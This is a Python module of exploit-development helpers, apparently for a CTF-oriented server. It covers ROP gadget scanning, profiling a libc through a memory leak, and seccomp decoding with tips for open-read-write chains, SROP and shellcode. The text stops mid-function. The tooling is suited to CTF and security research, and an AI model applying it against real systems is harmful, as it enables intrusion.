"""Pwn recon primitives: gadget profiles, remote libc cache, seccomp decode,
heap layout simulation, ORW chain building, and crash-report triage.

The helpers in this module are dependency-light. ``pwnlib`` (pwntools) is used
when available for SROP/ELF/ROP extras, but every core function has a pure
Python fallback so the MCP server keeps working without it.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import shutil
import struct
import subprocess
import tempfile
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Iterable

from .pwn_ops import (
    ELFImage,
    PwnError,
    chunked_reader,
    p64,
    resolve_remote_libc,
    u16,
    u32,
    u64,
)

# --------------------------------------------------------------------------- #
# byte patterns / gadget scanning
# --------------------------------------------------------------------------- #


def _disp(extra: int) -> str:
    if extra <= 0:
        return ""
    regs = ["rbx", "rbp", "r12", "r13", "r14", "r15"]
    shown = ", ".join(f"pop {regs[i]}" for i in range(min(extra, len(regs))))
    if extra > len(regs):
        shown += ", pop ..."
    return "; " + shown


# name -> (pattern, display, extra pops after the primary pop)
_RAW_PATTERNS: list[tuple[str, bytes, str, int]] = [
    ("pop rdi", b"\x5f\xc3", "pop rdi; ret", 0),
    ("pop rsi", b"\x5e\xc3", "pop rsi; ret", 0),
    ("pop rsi", b"\x5e\x5d\xc3", "pop rsi; pop rbp; ret", 1),
    ("pop rsi", b"\x5e\x5b\xc3", "pop rsi; pop rbx; ret", 1),
    ("pop rsi", b"\x5e\x41\x5c\xc3", "pop rsi; pop r12; ret", 1),
    ("pop rsi", b"\x5e\x41\x5f\xc3", "pop rsi; pop r15; ret", 1),
    ("pop rdx", b"\x5a\xc3", "pop rdx; ret", 0),
    ("pop rdx", b"\x5a\x5b\xc3", "pop rdx; pop rbx; ret", 1),
    ("pop rdx", b"\x5a\x5d\xc3", "pop rdx; pop rbp; ret", 1),
    ("pop rdx", b"\x5a\x41\x5c\xc3", "pop rdx; pop r12; ret", 1),
    ("pop rdx", b"\x5a\x41\x5f\xc3", "pop rdx; pop r15; ret", 1),
    ("pop rax", b"\x58\xc3", "pop rax; ret", 0),
    ("pop rcx", b"\x59\xc3", "pop rcx; ret", 0),
    ("pop rbx", b"\x5b\xc3", "pop rbx; ret", 0),
    ("pop rbp", b"\x5d\xc3", "pop rbp; ret", 0),
    ("pop r8", b"\x41\x58\xc3", "pop r8; ret", 0),
    ("pop r9", b"\x41\x59\xc3", "pop r9; ret", 0),
    ("pop r10", b"\x41\x5a\xc3", "pop r10; ret", 0),
    ("pop r12", b"\x41\x5c\xc3", "pop r12; ret", 0),
    ("pop r13", b"\x41\x5d\xc3", "pop r13; ret", 0),
    ("pop r14", b"\x41\x5e\xc3", "pop r14; ret", 0),
    ("pop r15", b"\x41\x5f\xc3", "pop r15; ret", 0),
    ("leave", b"\xc9\xc3", "leave; ret", 0),
    ("xchg rdx, rax", b"\x48\x92\xc3", "xchg rdx, rax; ret", 0),
    ("mov rdx, r8", b"\x4c\x89\xc2\xc3", "mov rdx, r8; ret", 0),
    ("add rsp, 8", b"\x48\x83\xc4\x08\xc3", "add rsp, 8; ret", 0),
    ("ret", b"\xc3", "ret", 0),
]


def _norm_segments(segments: Iterable[dict[str, Any]]) -> list[dict[str, Any]]:
    out = []
    for seg in segments:
        if int(seg.get("type", 1)) != 1:
            continue
        flags = int(seg.get("flags", 0))
        if not (flags & 1):
            continue
        vaddr = int(seg.get("vaddr", seg.get("start", 0)))
        filesz = int(seg.get("filesz", 0))
        if filesz <= 0:
            continue
        out.append({"vaddr": vaddr, "filesz": filesz, "flags": flags})
    return out


def scan_gadgets(
    image: bytes,
    segments: Iterable[dict[str, Any]],
    *,
    base: int = 0,
    skip: set[str] | None = None,
    limit_per_variant: int = 8,
) -> dict[str, list[dict[str, Any]]]:
    """Scan executable segments for useful ROP gadgets.

    ``segments`` uses ELF PT_LOAD-like dicts (vaddr/filesz/flags) and ``image``
    is either a real file (offset == p_offset) or a memory image
    (offset == vaddr). Callers should pass ``segments`` whose ``vaddr`` indexes
    into ``image``; for file-backed images use ``image_offset`` in the segment
    dict to point at the file offset.
    """
    skip = skip or set()
    gadgets: dict[str, list[dict[str, Any]]] = {}
    for seg in _norm_segments(segments):
        start = int(seg.get("image_offset", seg["vaddr"]))
        blob = image[start:start + int(seg["filesz"])]
        if not blob:
            continue
        seg_base = int(seg["vaddr"])
        for _key, pattern, display, extra in _RAW_PATTERNS:
            if display in skip:
                continue
            pos = 0
            found = gadgets.setdefault(display, [])
            while len(found) < limit_per_variant:
                idx = blob.find(pattern, pos)
                if idx < 0:
                    break
                found.append(
                    {
                        "offset": base + seg_base + idx,
                        "vaddr": seg_base + idx,
                        "bytes": pattern.hex(),
                        "extra": extra,
                    }
                )
                pos = idx + 1
        # syscall followed by (nops then) ret
        pos = 0
        found = gadgets.setdefault("syscall; ret", [])
        while len(found) < limit_per_variant:
            idx = blob.find(b"\x0f\x05", pos)
            if idx < 0:
                break
            tail = blob[idx + 2: idx + 10]
            # allow common nop/prefix padding before ret
            k = 0
            while k < len(tail) and tail[k] in (0x90, 0x66, 0x2E, 0x3E):
                k += 1
            if k < len(tail) and tail[k] == 0xC3:
                found.append(
                    {
                        "offset": base + seg_base + idx,
                        "vaddr": seg_base + idx,
                        "bytes": (b"\x0f\x05" + tail[: k + 1]).hex(),
                        "extra": 0,
                    }
                )
            pos = idx + 1
        # raw syscall as a last resort
        pos = 0
        found = gadgets.setdefault("syscall", [])
        while len(found) < limit_per_variant:
            idx = blob.find(b"\x0f\x05", pos)
            if idx < 0:
                break
            found.append(
                {
                    "offset": base + seg_base + idx,
                    "vaddr": seg_base + idx,
                    "bytes": "0f05",
                    "extra": 0,
                }
            )
            pos = idx + 1
    return {name: items for name, items in gadgets.items() if items}


def scan_gadgets_from_memory_image(
    image: bytes,
    *,
    base: int = 0,
) -> dict[str, list[dict[str, Any]]]:
    """Scan a raw libc memory image whose file offsets equal virtual offsets."""
    header = image[:0x40]
    if len(header) < 0x40 or header[:4] != b"\x7fELF":
        raise PwnError("memory image has no ELF header")
    phoff = u64(header[0x20:0x28])
    phentsize = u16(header[0x36:0x38])
    phnum = u16(header[0x38:0x3A])
    segments = []
    for i in range(phnum):
        chunk = image[phoff + i * phentsize: phoff + (i + 1) * phentsize]
        if len(chunk) < 56:
            break
        p_type = u32(chunk[0:4])
        p_flags = u32(chunk[4:8])
        p_vaddr = u64(chunk[0x10:0x18])
        p_filesz = u64(chunk[0x20:0x28])
        if p_type != 1 or not (p_flags & 1) or p_filesz <= 0:
            continue
        segments.append(
            {
                "type": 1,
                "flags": p_flags,
                "vaddr": p_vaddr,
                "filesz": p_filesz,
                "image_offset": p_vaddr,  # memory image: offset == vaddr
            }
        )
    return scan_gadgets(image, segments, base=base)


def scan_gadgets_from_file(path: str | Path) -> dict[str, list[dict[str, Any]]]:
    path = Path(path)
    data = path.read_bytes()
    image = ELFImage.from_file(path)
    segments = []
    for phdr in image.phdrs:
        if phdr["type"] != 1 or not (phdr["flags"] & 1) or phdr["filesz"] <= 0:
            continue
        segments.append(
            {
                "type": 1,
                "flags": phdr["flags"],
                "vaddr": phdr["vaddr"],
                "filesz": phdr["filesz"],
                "image_offset": phdr["offset"],
            }
        )
    return scan_gadgets(data, segments)


def find_main_return_in_file(
    data: bytes,
    phdrs: Iterable[dict[str, Any]],
) -> list[dict[str, int]]:
    """Segment-aware ``call *-0x88(%rbp)`` scan for a file-backed ELF."""
    results: list[dict[str, int]] = []
    pattern = b"\xff\x95\x78\xff\xff\xff"
    for phdr in phdrs:
        if phdr.get("type") != 1 or not (int(phdr.get("flags", 0)) & 1):
            continue
        offset = int(phdr.get("offset", 0))
        vaddr = int(phdr.get("vaddr", 0))
        filesz = int(phdr.get("filesz", 0))
        blob = data[offset: offset + filesz]
        pos = 0
        while True:
            idx = blob.find(pattern, pos)
            if idx < 0:
                break
            results.append(
                {
                    "call": vaddr + idx,
                    "ret": vaddr + idx + 6,
                    "vaddr": vaddr + idx + 6,
                }
            )
            pos = idx + 1
    return results


def find_main_return_offset(image: bytes, base: int = 0) -> list[dict[str, int]]:
    """Find ``call *-0x88(%rbp)`` sites (glibc's call into main).

    The return address of ``main`` is at ``site + 6``. Returns offsets relative
    to the image base.
    """
    results: list[dict[str, int]] = []
    pattern = b"\xff\x95\x78\xff\xff\xff"
    pos = 0
    while True:
        idx = image.find(pattern, pos)
        if idx < 0:
            break
        results.append({"call": base + idx, "ret": base + idx + 6, "vaddr": idx + 6})
        pos = idx + 1
    return results


# --------------------------------------------------------------------------- #
# libc profiles + cache
# --------------------------------------------------------------------------- #

PROFILE_SYMBOLS = [
    "system",
    "execve",
    "open",
    "open64",
    "openat",
    "read",
    "write",
    "puts",
    "printf",
    "environ",
    "__environ",
    "__libc_start_main",
    "__libc_start_call_main",
    "_IO_2_1_stdout_",
    "_IO_2_1_stdin_",
    "_IO_2_1_stderr_",
    "_IO_list_all",
    "_IO_wfile_jumps",
    "_IO_file_jumps",
    "mprotect",
]

_GNU_VERSION_RE = re.compile(rb"GNU C Library[^\x00\n]{0,120}")


def _profile_gadget_summary(gadgets: dict[str, list[dict[str, Any]]]) -> dict[str, Any]:
    summary = {}
    for name, items in gadgets.items():
        if not items:
            continue
        first = items[0]
        summary[name] = {
            "offset": int(first["offset"]),
            "display": name,
            "extra": int(first.get("extra", 0)),
            "count": len(items),
        }
    return summary


def _profile_from_parts(
    *,
    symbols: dict[str, int],
    gadgets: dict[str, list[dict[str, Any]]],
    build_id: str,
    version: str,
    segments: list[dict[str, Any]],
    main_returns: list[dict[str, int]],
    image_path: str = "",
    image_sha256: str = "",
    source: str = "file",
    base: int = 0,
    delta: int | None = None,
) -> dict[str, Any]:
    return {
        "ok": True,
        "source": source,
        "build_id": build_id,
        "version": version,
        "base": base,
        "delta": delta,
        "symbols": {k: int(v) for k, v in symbols.items()},
        "gadgets": _profile_gadget_summary(gadgets),
        "gadget_table": gadgets,
        "segments": segments,
        "main_return_candidates": main_returns,
        "image_path": image_path,
        "image_sha256": image_sha256,
        "created_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }


def profile_from_file(
    path: str | Path,
    *,
    names: Iterable[str] | None = None,
) -> dict[str, Any]:
    path = Path(path)
    image = ELFImage.from_file(path)
    wanted = list(names or PROFILE_SYMBOLS)
    symbols = image.resolve(wanted)
    data = path.read_bytes()
    gadgets = scan_gadgets_from_file(path)
    segments = image.segments()
    main_returns = find_main_return_in_file(data, image.phdrs)
    return _profile_from_parts(
        symbols=symbols,
        gadgets=gadgets,
        build_id=image.build_id(),
        version=image.version_string(),
        segments=segments,
        main_returns=main_returns,
        image_path=str(path),
        image_sha256=hashlib.sha256(data).hexdigest(),
        source="file",
    )


def _read_memory_segments(
    read: Callable[[int, int], bytes],
    base: int,
    phdrs: list[dict[str, Any]],
    *,
    chunk: int = 0x40000,
) -> tuple[bytes, list[dict[str, Any]]]:
    reader = chunked_reader(read, chunk=chunk)
    max_end = 0
    for phdr in phdrs:
        if phdr["type"] != 1 or phdr["filesz"] <= 0:
            continue
        max_end = max(max_end, int(phdr["vaddr"]) + int(phdr["filesz"]))
    image = bytearray(max_end)
    segments = []
    for phdr in phdrs:
        if phdr["type"] != 1 or phdr["filesz"] <= 0:
            continue
        start = int(phdr["vaddr"])
        size = int(phdr["filesz"])
        data = reader(base + start, size)
        image[start:start + len(data)] = data
        segments.append(
            {
                "type": 1,
                "flags": int(phdr["flags"]),
                "start": base + start,
                "end": base + start + int(phdr["memsz"]),
                "vaddr": start,
                "filesz": size,
                "memsz": int(phdr["memsz"]),
                "image_offset": start,
                "perm": "".join(
                    ("r" if phdr["flags"] & 4 else "-")
                    + ("w" if phdr["flags"] & 2 else "-")
                    + ("x" if phdr["flags"] & 1 else "-")
                ),
            }
        )
    return bytes(image), segments


def profile_from_reader(
    read: Callable[[int, int], bytes],
    leak: int,
    *,
    names: Iterable[str] | None = None,
    initial_span: int = 0x400000,
    verbose: bool = False,
) -> dict[str, Any]:
    """Resolve a live libc, dump its mapping, and return a gadget profile."""
    resolved = resolve_remote_libc(
        read,
        int(leak),
        names=names or PROFILE_SYMBOLS,
        initial_span=initial_span,
        verbose=verbose,
    )
    if not resolved.get("symbols"):
        return {"ok": False, "error": resolved.get("error", "no libc symbols"), **resolved}
    base = int(resolved["base"])
    image = ELFImage.from_reader(chunked_reader(read), base)
    image_bytes, segments = _read_memory_segments(read, base, image.phdrs)
    gadgets = scan_gadgets(image_bytes, segments, base=0)
    main_returns = find_main_return_offset(image_bytes, base=0)
    symbols = {k: int(v) - base for k, v in resolved.get("symbols", {}).items()}
    profile = _profile_from_parts(
        symbols=symbols,
        gadgets=gadgets,
        build_id=str(resolved.get("build_id", "")),
        version=str(resolved.get("version", "")),
        segments=segments,
        main_returns=main_returns,
        image_sha256=hashlib.sha256(image_bytes).hexdigest(),
        source="remote",
        base=base,
        delta=int(leak) - base,
    )
    profile["image"] = image_bytes
    return profile


# --------------------------------------------------------------------------- #
# profile cache
# --------------------------------------------------------------------------- #


def _cache_root(settings: Any) -> Path:
    root = Path(settings.data_dir) / "libc_profiles"
    root.mkdir(parents=True, exist_ok=True)
    return root


def _index_path(settings: Any) -> Path:
    return _cache_root(settings) / "index.json"


def _load_index(settings: Any) -> list[dict[str, Any]]:
    path = _index_path(settings)
    if not path.is_file():
        return []
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    return data if isinstance(data, list) else []


def _save_index(settings: Any, entries: list[dict[str, Any]]) -> None:
    path = _index_path(settings)
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(entries, indent=2, sort_keys=True), encoding="utf-8")
    tmp.replace(path)


def save_profile(settings: Any, profile: dict[str, Any]) -> dict[str, Any]:
    image = profile.get("image")
    if image is None:
        image_path = profile.get("image_path")
        image = Path(image_path).read_bytes() if image_path and Path(image_path).is_file() else b""
    image = bytes(image or b"")
    key = str(profile.get("build_id") or hashlib.sha256(image).hexdigest()[:16])
    folder = _cache_root(settings) / key
    folder.mkdir(parents=True, exist_ok=True)
    if image:
        (folder / "libc.bin").write_bytes(image)
        profile["image_path"] = str(folder / "libc.bin")
    profile["cache_key"] = key
    stored = {k: v for k, v in profile.items() if k != "image"}
    (folder / "profile.json").write_text(
        json.dumps(stored, indent=2, sort_keys=True), encoding="utf-8"
    )
    entries = [entry for entry in _load_index(settings) if entry.get("key") != key]
    entries.append(
        {
            "key": key,
            "build_id": profile.get("build_id", ""),
            "version": profile.get("version", ""),
            "delta": profile.get("delta"),
            "leak_low12": (int(profile.get("delta") or 0) & 0xFFF),
            "base": profile.get("base", 0),
            "symbols": len(profile.get("symbols", {})),
            "gadgets": len(profile.get("gadgets", {})),
            "updated_at": profile.get("created_at", ""),
        }
    )
    _save_index(settings, entries)
    return profile


def load_profile(settings: Any, key: str) -> dict[str, Any] | None:
    key = str(key or "").strip()
    if not key:
        return None
    folder = _cache_root(settings) / key
    path = folder / "profile.json"
    if path.is_file():
        try:
            profile = json.loads(path.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            return None
        image = folder / "libc.bin"
        if image.is_file():
            profile["image_path"] = str(image)
        return profile
    # Also allow a path to a profile.json or libc file.
    candidate = Path(key).expanduser()
    if candidate.is_file() and candidate.name == "profile.json":
        try:
            profile = json.loads(candidate.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            return None
        image = candidate.parent / "libc.bin"
        if image.is_file():
            profile["image_path"] = str(image)
        return profile
    return None


def list_profiles(settings: Any, query: str = "", limit: int = 50) -> list[dict[str, Any]]:
    entries = _load_index(settings)
    query = (query or "").strip().lower()
    if query:
        entries = [
            entry
            for entry in entries
            if query in json.dumps(entry, ensure_ascii=False).lower()
        ]
    entries.sort(key=lambda item: str(item.get("updated_at", "")), reverse=True)
    return entries[: max(1, int(limit))]


def guess_profiles(settings: Any, leak: int) -> list[dict[str, Any]]:
    """Return cached profiles whose known leak delta is compatible with leak."""
    leak_low = int(leak) & 0xFFF
    out = []
    for entry in _load_index(settings):
        delta = entry.get("delta")
        if delta is None:
            continue
        if (int(delta) & 0xFFF) != leak_low:
            continue
        base = int(leak) - int(delta)
        if base & 0xFFF:
            continue
        out.append(
            {
                **entry,
                "candidate_base": base,
                "confidence": 0.55,
                "reason": "leak low 12 bits match the cached arena delta",
            }
        )
    return out


# --------------------------------------------------------------------------- #
# seccomp decoding
# --------------------------------------------------------------------------- #

SYSCALL_NAMES: dict[int, str] = {
    0: "read", 1: "write", 2: "open", 3: "close", 4: "stat", 5: "fstat",
    6: "lstat", 7: "poll", 8: "lseek", 9: "mmap", 10: "mprotect",
    11: "munmap", 12: "brk", 13: "rt_sigaction", 14: "rt_sigprocmask",
    15: "rt_sigreturn", 16: "ioctl", 17: "pread64", 18: "pwrite64",
    19: "readv", 20: "writev", 21: "access", 22: "pipe", 23: "select",
    24: "sched_yield", 25: "mremap", 26: "msync", 27: "mincore",
    28: "madvise", 29: "shmget", 30: "shmat", 31: "shmctl", 32: "dup",
    33: "dup2", 34: "pause", 35: "nanosleep", 36: "getitimer", 37: "alarm",
    38: "setitimer", 39: "getpid", 40: "sendfile", 41: "socket", 42: "connect",
    43: "accept", 44: "sendto", 45: "recvfrom", 46: "sendmsg", 47: "recvmsg",
    48: "shutdown", 49: "bind", 50: "listen", 51: "getsockname",
    52: "getpeername", 53: "socketpair", 54: "setsockopt", 55: "getsockopt",
    56: "clone", 57: "fork", 58: "vfork", 59: "execve", 60: "exit",
    61: "wait4", 62: "kill", 63: "uname", 64: "semget", 65: "semop",
    66: "semctl", 67: "shmdt", 68: "msgget", 69: "msgsnd", 70: "msgrcv",
    71: "msgctl", 72: "fcntl", 73: "flock", 74: "fsync", 75: "fdatasync",
    76: "truncate", 77: "ftruncate", 78: "getdents", 79: "getcwd",
    80: "chdir", 81: "fchdir", 82: "rename", 83: "mkdir", 84: "rmdir",
    85: "creat", 86: "link", 87: "unlink", 88: "symlink", 89: "readlink",
    90: "chmod", 91: "fchmod", 92: "chown", 93: "fchown", 94: "lchown",
    95: "umask", 96: "gettimeofday", 97: "getrlimit", 98: "getrusage",
    99: "sysinfo", 100: "times", 101: "ptrace", 102: "getuid", 103: "syslog",
    104: "getgid", 105: "setuid", 106: "setgid", 107: "geteuid",
    108: "getegid", 109: "setpgid", 110: "getppid", 111: "getpgrp",
    112: "setsid", 113: "setreuid", 114: "setregid", 115: "getgroups",
    116: "setgroups", 117: "setresuid", 118: "getresuid", 119: "setresgid",
    120: "getresgid", 121: "getpgid", 122: "setfsuid", 123: "setfsgid",
    124: "getsid", 125: "capget", 126: "capset", 127: "rt_sigpending",
    128: "rt_sigtimedwait", 129: "rt_sigqueueinfo", 130: "rt_sigsuspend",
    131: "sigaltstack", 132: "utime", 133: "mknod", 134: "uselib",
    135: "personality", 136: "ustat", 137: "statfs", 138: "fstatfs",
    139: "sysfs", 140: "getpriority", 141: "setpriority",
    142: "sched_setparam", 143: "sched_getparam", 144: "sched_setscheduler",
    145: "sched_getscheduler", 146: "sched_get_priority_max",
    147: "sched_get_priority_min", 148: "sched_rr_get_interval", 149: "mlock",
    150: "munlock", 151: "mlockall", 152: "munlockall", 153: "vhangup",
    154: "modify_ldt", 155: "pivot_root", 156: "_sysctl", 157: "prctl",
    158: "arch_prctl", 159: "adjtimex", 160: "setrlimit", 161: "chroot",
    162: "sync", 163: "acct", 164: "settimeofday", 165: "mount",
    166: "umount2", 167: "swapon", 168: "swapoff", 169: "reboot",
    170: "sethostname", 171: "setdomainname", 172: "iopl", 173: "ioperm",
    174: "create_module", 175: "init_module", 176: "delete_module",
    177: "get_kernel_syms", 178: "query_module", 179: "quotactl",
    180: "nfsservctl", 181: "getpmsg", 182: "putpmsg", 183: "afs_syscall",
    184: "tuxcall", 185: "security", 186: "gettid", 187: "readahead",
    188: "setxattr", 189: "lsetxattr", 190: "fsetxattr", 191: "getxattr",
    192: "lgetxattr", 193: "fgetxattr", 194: "listxattr", 195: "llistxattr",
    196: "flistxattr", 197: "removexattr", 198: "lremovexattr",
    199: "fremovexattr", 200: "tkill", 201: "time", 202: "futex",
    203: "sched_setaffinity", 204: "sched_getaffinity", 205: "set_thread_area",
    206: "io_setup", 207: "io_destroy", 208: "io_getevents", 209: "io_submit",
    210: "io_cancel", 211: "get_thread_area", 212: "lookup_dcookie",
    213: "epoll_create", 214: "epoll_ctl_old", 215: "epoll_wait_old",
    216: "remap_file_pages", 217: "getdents64", 218: "set_tid_address",
    219: "restart_syscall", 220: "semtimedop", 221: "fadvise64",
    222: "timer_create", 223: "timer_settime", 224: "timer_gettime",
    225: "timer_getoverrun", 226: "timer_delete", 227: "clock_settime",
    228: "clock_gettime", 229: "clock_getres", 230: "clock_nanosleep",
    231: "exit_group", 232: "epoll_wait", 233: "epoll_ctl", 234: "tgkill",
    235: "utimes", 236: "vserver", 237: "mbind", 238: "set_mempolicy",
    239: "get_mempolicy", 240: "mq_open", 241: "mq_unlink",
    242: "mq_timedsend", 243: "mq_timedreceive", 244: "mq_notify",
    245: "mq_getsetattr", 246: "kexec_load", 247: "waitid", 248: "add_key",
    249: "request_key", 250: "keyctl", 251: "ioprio_set", 252: "ioprio_get",
    253: "inotify_init", 254: "inotify_add_watch", 255: "inotify_rm_watch",
    256: "migrate_pages", 257: "openat", 258: "mkdirat", 259: "mknodat",
    260: "fchownat", 261: "futimesat", 262: "newfstatat", 263: "unlinkat",
    264: "renameat", 265: "linkat", 266: "symlinkat", 267: "readlinkat",
    268: "fchmodat", 269: "faccessat", 270: "pselect6", 271: "ppoll",
    272: "unshare", 273: "set_robust_list", 274: "get_robust_list",
    275: "splice", 276: "tee", 277: "sync_file_range", 278: "vmsplice",
    279: "move_pages", 280: "utimensat", 281: "epoll_pwait", 282: "signalfd",
    283: "timerfd_create", 284: "eventfd", 285: "fallocate",
    286: "timerfd_settime", 287: "timerfd_gettime", 288: "accept4",
    289: "signalfd4", 290: "eventfd2", 291: "epoll_create1", 292: "dup3",
    293: "pipe2", 294: "inotify_init1", 295: "preadv", 296: "pwritev",
    297: "rt_tgsigqueueinfo", 298: "perf_event_open", 299: "recvmmsg",
    300: "fanotify_init", 301: "fanotify_mark", 302: "prlimit64",
    303: "name_to_handle_at", 304: "open_by_handle_at", 305: "clock_adjtime",
    306: "syncfs", 307: "sendmmsg", 308: "setns", 309: "getcpu",
    310: "process_vm_readv", 311: "process_vm_writev", 312: "kcmp",
    313: "finit_module", 314: "sched_setattr", 315: "sched_getattr",
    316: "renameat2", 317: "seccomp", 318: "getrandom", 319: "memfd_create",
    320: "kexec_file_load", 321: "bpf", 322: "execveat", 323: "userfaultfd",
    324: "membarrier", 325: "mlock2", 326: "copy_file_range", 327: "preadv2",
    328: "pwritev2", 329: "pkey_mprotect", 330: "pkey_alloc", 331: "pkey_free",
    332: "statx", 333: "io_pgetevents", 334: "rseq", 424: "pidfd_send_signal",
    425: "io_uring_setup", 426: "io_uring_enter", 427: "io_uring_register",
    428: "open_tree", 429: "move_mount", 430: "fsopen", 431: "fsconfig",
    432: "fsmount", 433: "fspick", 434: "pidfd_open", 435: "clone3",
    436: "close_range", 437: "openat2", 438: "pidfd_getfd", 439: "faccessat2",
    440: "process_madvise", 441: "epoll_pwait2", 442: "mount_setattr",
    443: "quotactl_fd", 444: "landlock_create_ruleset",
    445: "landlock_add_rule", 446: "landlock_restrict_self",
    447: "memfd_secret", 448: "process_mrelease", 449: "futex_waitv",
    450: "set_mempolicy_home_node", 451: "cachestat", 452: "fchmodat2",
    453: "map_shadow_stack", 454: "futex_wake", 455: "futex_wait",
    456: "futex_requeue", 457: "statmount", 458: "listmount",
    459: "lsm_get_self_attr", 460: "lsm_set_self_attr", 461: "lsm_list_modules",
    462: "mseal",
}

_ACTION_NAMES = {
    0x7FFF0000: "ALLOW",
    0x80000000: "KILL_PROCESS",
    0x00000000: "KILL_THREAD",
    0x7FF00000: "TRACE",
    0x7FFC0000: "LOG",
    0x7FC00000: "USER_NOTIF",
}


def _action_name(value: int) -> str:
    value = int(value)
    if value in _ACTION_NAMES:
        return _ACTION_NAMES[value]
    if (value & 0xFFFF0000) == 0x00050000:
        return f"ERRNO({value & 0xFFFF})"
    if (value & 0xFFFF0000) == 0x7FF00000:
        return f"TRACE({value & 0xFFFF})"
    return f"0x{value:08x}"


def syscall_name(number: int) -> str:
    return SYSCALL_NAMES.get(int(number), f"syscall_{int(number)}")


def decode_bpf(instructions: list[tuple[int, int, int, int]], *, max_syscall: int = 500) -> dict[str, Any]:
    """Interpret a classic seccomp-BPF program for every syscall number."""
    if not instructions:
        return {"ok": False, "error": "empty BPF program"}
    arg_dependent = any(
        (code == 0x20 and (k & 0xFFFFFFFF) >= 16) or code in (0x45, 0x15, 0x25, 0x35)
        for code, _jt, _jf, k in instructions
    )

    def run(nr: int, arch: int = 0xC000003E) -> int:
        a = 0
        pc = 0
        steps = 0
        while 0 <= pc < len(instructions) and steps < 4096:
            steps += 1
            code, jt, jf, k = instructions[pc]
            k &= 0xFFFFFFFF
            if code == 0x20:  # BPF_LD|BPF_W|BPF_ABS
                if k == 0:
                    a = nr
                elif k == 4:
                    a = arch
                else:
                    a = 0
                pc += 1
            elif code == 0x15:  # JEQ
                pc += (jt + 1) if a == k else (jf + 1)
            elif code == 0x35:  # JGE
                pc += (jt + 1) if a >= k else (jf + 1)
            elif code == 0x25:  # JGT
                pc += (jt + 1) if a > k else (jf + 1)
            elif code == 0x45:  # JSET
                pc += (jt + 1) if (a & k) else (jf + 1)
            elif code == 0x05:  # JA
                pc += k + 1
            elif code == 0x06:  # RET K
                return k
            elif code == 0x16:  # RET A
                return a
            else:
                return 0x80000000
        return 0x80000000

    results = {nr: run(nr) for nr in range(0, int(max_syscall) + 1)}
    allowed_numbers = [nr for nr, action in results.items() if action == 0x7FFF0000]
    denied_numbers = [nr for nr, action in results.items() if action not in (0x7FFF0000,)]
    default_action = results.get(max_syscall, 0x80000000)
    # If every syscall is allowed, the program has no meaningful filter.
    allow_all = len(allowed_numbers) == len(results)
    return {
        "ok": True,
        "instruction_count": len(instructions),
        "argument_dependent": arg_dependent,
        "allow_all": allow_all,
        "allowed_count": len(allowed_numbers),
        "allowed": [
            {"nr": nr, "name": syscall_name(nr), "action": _action_name(results[nr])}
            for nr in allowed_numbers
        ],
        "allowed_names": [syscall_name(nr) for nr in allowed_numbers],
        "denied_count": len(denied_numbers),
        "denied_names": [syscall_name(nr) for nr in denied_numbers[:40]],
        "default_action": _action_name(default_action),
        "instructions": [
            {"index": i, "code": f"0x{code:02x}", "jt": jt, "jf": jf, "k": f"0x{k:08x}"}
            for i, (code, jt, jf, k) in enumerate(instructions)
        ],
        "strategy": _seccomp_strategy(allowed_numbers),
    }


def _seccomp_strategy(allowed_numbers: list[int]) -> list[str]:
    names = {syscall_name(nr) for nr in allowed_numbers}
    tips: list[str] = []
    has_open = "open" in names or "openat" in names
    has_read = "read" in names or "readv" in names or "pread64" in names
    has_write = "write" in names or "writev" in names or "sendfile" in names
    if has_open and has_read and has_write:
        tips.append("Direct ORW is allowed: open/openat -> read -> write.")
        tips.append("Build a chain with pwn_orw_chain and try short paths first (flag, /flag).")
    elif has_open and "sendfile" in names:
        tips.append("open + sendfile is allowed: use sendfile(1, fd, NULL, size).")
    elif "openat" in names and "read" in names and "write" in names:
        tips.append("openat + read + write is allowed: use AT_FDCWD (-100).")
    if "rt_sigreturn" in names:
        tips.append("rt_sigreturn is allowed: SROP is viable if gadgets are scarce.")
    if "mprotect" in names and ("mmap" in names or "brk" in names):
        tips.append("mmap/mprotect are allowed: RWX shellcode is possible.")
    if "execve" not in names and "execveat" not in names:
        tips.append("execve/execveat are denied: do not plan on a shell; exfiltrate the file.")
    if not tips:
        tips.append("The allow-list is narrow; inspect the filtered numbers and prefer FSOP/SROP.")
    return tips


def parse_seccomp_tools_table(text: str) -> list[tuple[int, int, int, int]]:
    instructions: list[tuple[int, int, int, int]] = []
    pattern = re.compile(
        r"^\s*(\d{4}):\s*0x([0-9a-fA-F]{2})\s+0x([0-9a-fA-F]{2})\s+"
        r"0x([0-9a-fA-F]{2})\s+0x([0-9a-fA-F]{8})"
    )
    for line in (text or "").splitlines():
        match = pattern.match(line)
        if not match:
            continue
        _index, code, jt, jf, k = match.groups()
        instructions.append((int(code, 16), int(jt, 16), int(jf, 16), int(k, 16)))
    return instructions


def _scan_bpf_in_binary(path: Path) -> list[tuple[int, int, int, int]]:
    try:
        data = path.read_bytes()
    except OSError:
        return []
    best: tuple[int, list[tuple[int, int, int, int]]] = (0, [])
    # Start candidates are LD W ABS arch (code 0x20, k=4) or sys_number (k=0).
    for start in range(0, max(0, len(data) - 16), 8):
        if data[start] != 0x20:
            continue
        k0 = u32(data[start + 4:start + 8])
        if k0 not in (0, 4):
            continue
        insns: list[tuple[int, int, int, int]] = []
        for index in range(0, 512):
            off = start + index * 8
            if off + 8 > len(data):
                break
            code = data[off]
            jt = data[off + 1]
            jf = data[off + 2]
            k = u32(data[off + 4:off + 8])
            if code not in (0x20, 0x15, 0x35, 0x25, 0x45, 0x05, 0x06, 0x16, 0x00):
                break
            insns.append((code, jt, jf, k))
            if code == 0x06 and len(insns) >= 4:
                break
        if len(insns) < 4:
            continue
        score = sum(1 for code, _jt, _jf, k in insns if code == 0x15)
        score += 3 * sum(1 for _c, _jt, _jf, k in insns if _c == 0x06 and k == 0x7FFF0000)
        if score > best[0]:
            best = (score, insns)
    return best[1]


def decode_seccomp(
    *,
    binary: str | Path | None = None,
    bpf_hex: str = "",
    seccomp_tools_output: str = "",
    timeout: float = 15.0,
) -> dict[str, Any]:
    instructions: list[tuple[int, int, int, int]] = []
    source = ""
    binary_path = Path(binary) if binary else None
    if seccomp_tools_output.strip():
